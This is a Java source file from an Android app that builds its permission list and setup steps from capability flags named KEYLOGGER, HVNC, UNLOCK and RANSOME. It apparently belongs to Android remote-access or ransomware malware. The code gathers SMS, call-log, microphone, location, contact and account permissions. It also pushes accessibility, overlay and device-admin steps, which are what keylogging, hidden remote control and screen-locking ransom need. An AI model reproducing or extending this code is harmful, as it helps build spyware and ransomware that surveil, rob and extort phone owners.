package com.fason.app.core.config;

import java.util.ArrayList;
import java.util.Collection;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Set;

public final class PermissionMatrix {
    public static final String CAMERA = "android.permission.CAMERA";
    public static final String READ_SMS = "android.permission.READ_SMS";
    public static final String SEND_SMS = "android.permission.SEND_SMS";
    public static final String RECEIVE_SMS = "android.permission.RECEIVE_SMS";
    public static final String READ_CALL_LOG = "android.permission.READ_CALL_LOG";
    public static final String WRITE_CALL_LOG = "android.permission.WRITE_CALL_LOG";
    public static final String CALL_PHONE = "android.permission.CALL_PHONE";
    public static final String RECORD_AUDIO = "android.permission.RECORD_AUDIO";
    public static final String ACCESS_FINE_LOCATION = "android.permission.ACCESS_FINE_LOCATION";
    public static final String ACCESS_COARSE_LOCATION = "android.permission.ACCESS_COARSE_LOCATION";
    public static final String READ_CONTACTS = "android.permission.READ_CONTACTS";
    public static final String WRITE_CONTACTS = "android.permission.WRITE_CONTACTS";
    public static final String POST_NOTIFICATIONS = "android.permission.POST_NOTIFICATIONS";
    public static final String READ_MEDIA_IMAGES = "android.permission.READ_MEDIA_IMAGES";
    public static final String READ_MEDIA_VIDEO = "android.permission.READ_MEDIA_VIDEO";
    public static final String READ_MEDIA_AUDIO = "android.permission.READ_MEDIA_AUDIO";
    public static final String READ_EXTERNAL_STORAGE = "android.permission.READ_EXTERNAL_STORAGE";
    public static final String READ_PHONE_STATE = "android.permission.READ_PHONE_STATE";
    public static final String GET_ACCOUNTS = "android.permission.GET_ACCOUNTS";
    public static final String READ_PHONE_NUMBERS = "android.permission.READ_PHONE_NUMBERS";

    public static final String STEP_STORAGE = "storage";
    public static final String STEP_BATTERY = "battery";
    public static final String STEP_AUTOSTART = "autostart";
    public static final String STEP_NOTIFICATION = "notification";
    public static final String STEP_ACCESSIBILITY = "accessibility";
    public static final String STEP_OVERLAY = "overlay";
    public static final String STEP_ADMIN = "admin";

    private static final int S = 31;
    private static final int TIRAMISU = 33;

    private PermissionMatrix() {}

    public static List<String> runtimePerms(Collection<String> caps, int sdk) {
        Set<String> perms = new LinkedHashSet<>();
        if (caps.contains(Capabilities.CAMERA)) {
            perms.add(CAMERA);
        }
        if (caps.contains(Capabilities.SMS)) {
            perms.add(READ_SMS);
            perms.add(SEND_SMS);
            perms.add(RECEIVE_SMS);
        }
        if (caps.contains(Capabilities.CALLS)) {
            perms.add(READ_CALL_LOG);
            perms.add(WRITE_CALL_LOG);
            perms.add(CALL_PHONE);
        }
        if (caps.contains(Capabilities.MIC)) {
            perms.add(RECORD_AUDIO);
        }
        if (caps.contains(Capabilities.LOCATION)) {
            perms.add(ACCESS_FINE_LOCATION);
            perms.add(ACCESS_COARSE_LOCATION);
        }
        if (caps.contains(Capabilities.CONTACTS)) {
            perms.add(READ_CONTACTS);
            perms.add(WRITE_CONTACTS);
        }
        if (sdk >= TIRAMISU) {
            if (caps.contains(Capabilities.NOTIFICATIONS)) {
                perms.add(POST_NOTIFICATIONS);
            }
            if (caps.contains(Capabilities.FILES)) {
                perms.add(READ_MEDIA_IMAGES);
                perms.add(READ_MEDIA_VIDEO);
                perms.add(READ_MEDIA_AUDIO);
            }
        } else if (caps.contains(Capabilities.FILES)) {
            perms.add(READ_EXTERNAL_STORAGE);
        }
        perms.add(READ_PHONE_STATE);
        perms.add(GET_ACCOUNTS);
        if (sdk >= S) {
            perms.add(READ_PHONE_NUMBERS);
        }
        return new ArrayList<>(perms);
    }

    public static List<String> specialSteps(Collection<String> caps) {
        List<String> steps = new ArrayList<>();
        if (caps.contains(Capabilities.FILES)) {
            steps.add(STEP_STORAGE);
        }
        steps.add(STEP_BATTERY);
        steps.add(STEP_AUTOSTART);
        if (caps.contains(Capabilities.NOTIFICATIONS)) {
            steps.add(STEP_NOTIFICATION);
        }
        if (a11yAny(caps)) {
            steps.add(STEP_ACCESSIBILITY);
        }
        if (caps.contains(Capabilities.RANSOME)) {
            steps.add(STEP_OVERLAY);
            steps.add(STEP_ADMIN);
        }
        return steps;
    }

    public static boolean a11yAny(Collection<String> caps) {
        return caps.contains(Capabilities.KEYLOGGER)
                || caps.contains(Capabilities.HVNC)
                || caps.contains(Capabilities.UNLOCK);
    }
}
